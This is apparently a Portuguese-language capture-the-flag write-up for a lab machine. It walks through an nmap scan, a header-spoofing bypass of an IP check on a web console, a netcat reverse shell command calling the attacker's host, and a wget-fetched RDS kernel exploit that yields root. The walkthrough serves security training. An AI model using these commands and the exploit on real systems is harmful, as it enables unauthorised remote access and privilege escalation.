# Maq165 - Webconsole — Hacking Essentials

- **Plataforma:** Hacking Essentials (Sec4Us)
- **Categoria:** WEB Hacking Nível Fácil
- **Alvo:** `192.168.10.165` (`webshell`)
- **Data:** 18/03/2026 *(extraída do log do `wget`)*

---

## Dica da Máquina

> Servidor webconsole do Labpentest Brasil. Divirta-se e procure descobrir o(s) ponto(s) de vulnerabilidade desta máquina e capture a flag!

## 1. Reconhecimento e Varredura

Executei o `nmap`:

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 5.1p1 Debian 6ubuntu2 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.2.11 ((Ubuntu) PHP/5.2.6-3ubuntu4.6 with Suhosin-Patch)
Service Info: OS: Linux
```

## 2. Bypass de Restrição de IP e Reverse Shell

> _[Nota: capturas de tela originais do Notion removidas neste export.]_

Na porta `80`, havia um terminal web interativo que recusava comandos informando que o IP não estava autorizado. Interceptando a requisição POST (parâmetro `data`), adicionei os cabeçalhos HTTP de spoofing de origem local:

- `X-Forwarded-For: 127.0.0.1`
- `X-Remote-Addr: 127.0.0.1`

O servidor aceitou a requisição e passou a executar os comandos enviados. Confirmando a presença do `netcat`, disparei uma *reverse shell*:

```text
data=nc 192.168.100.2 9044 -e /bin/bash
```

## 3. Escalação de Privilégios (`RDS` — `15285.c`)

Para escalar privilégios a partir de `www-data`, utilizei o exploit de escalação local para sockets **RDS (Reliable Datagram Sockets)** (`15285.c`, de Dan Rosenberg, para kernel Linux `>= 2.6.30`).

<details>
<summary>Resumo da vulnerabilidade e do exploit</summary>

A falha no protocolo RDS permitia que o kernel copiasse dados usando `__copy_*_user_inatomic` sem validar se o ponteiro pertencia ao espaço de usuário, possibilitando escrita em endereços de memória do kernel. O exploit resolve `prepare_kernel_cred`, `commit_creds` e `cap_ptrace_traceme`, sobrescreve temporariamente o ponteiro de função para executar `commit_creds(prepare_kernel_cred(0))`, dispara `ptrace(PTRACE_TRACEME, ...)` e depois restaura o ponteiro original.

</details>

Transferi o binário compilado estaticamente (`rds_static`) via `wget` e o executei:

```bash
wget http://192.168.100.2/rds_static
chmod +x rds_static
./rds_static
```

```text
[*] Linux kernel >= 2.6.30 RDS socket exploit
[*] by Dan Rosenberg
[+] Resolved commit_creds to 0xc01645d0
[+] Resolved prepare_kernel_cred to 0xc01647d0
[*] Triggering payload...
[*] Restoring function pointer...
# whoami
root
```

Estabilizei a shell `root` com:

```bash
python -c 'import pty; pty.spawn("/bin/bash");'
```

*(Nota: o writeup original confirma o acesso `root`, sem o valor da flag colado na página.)*
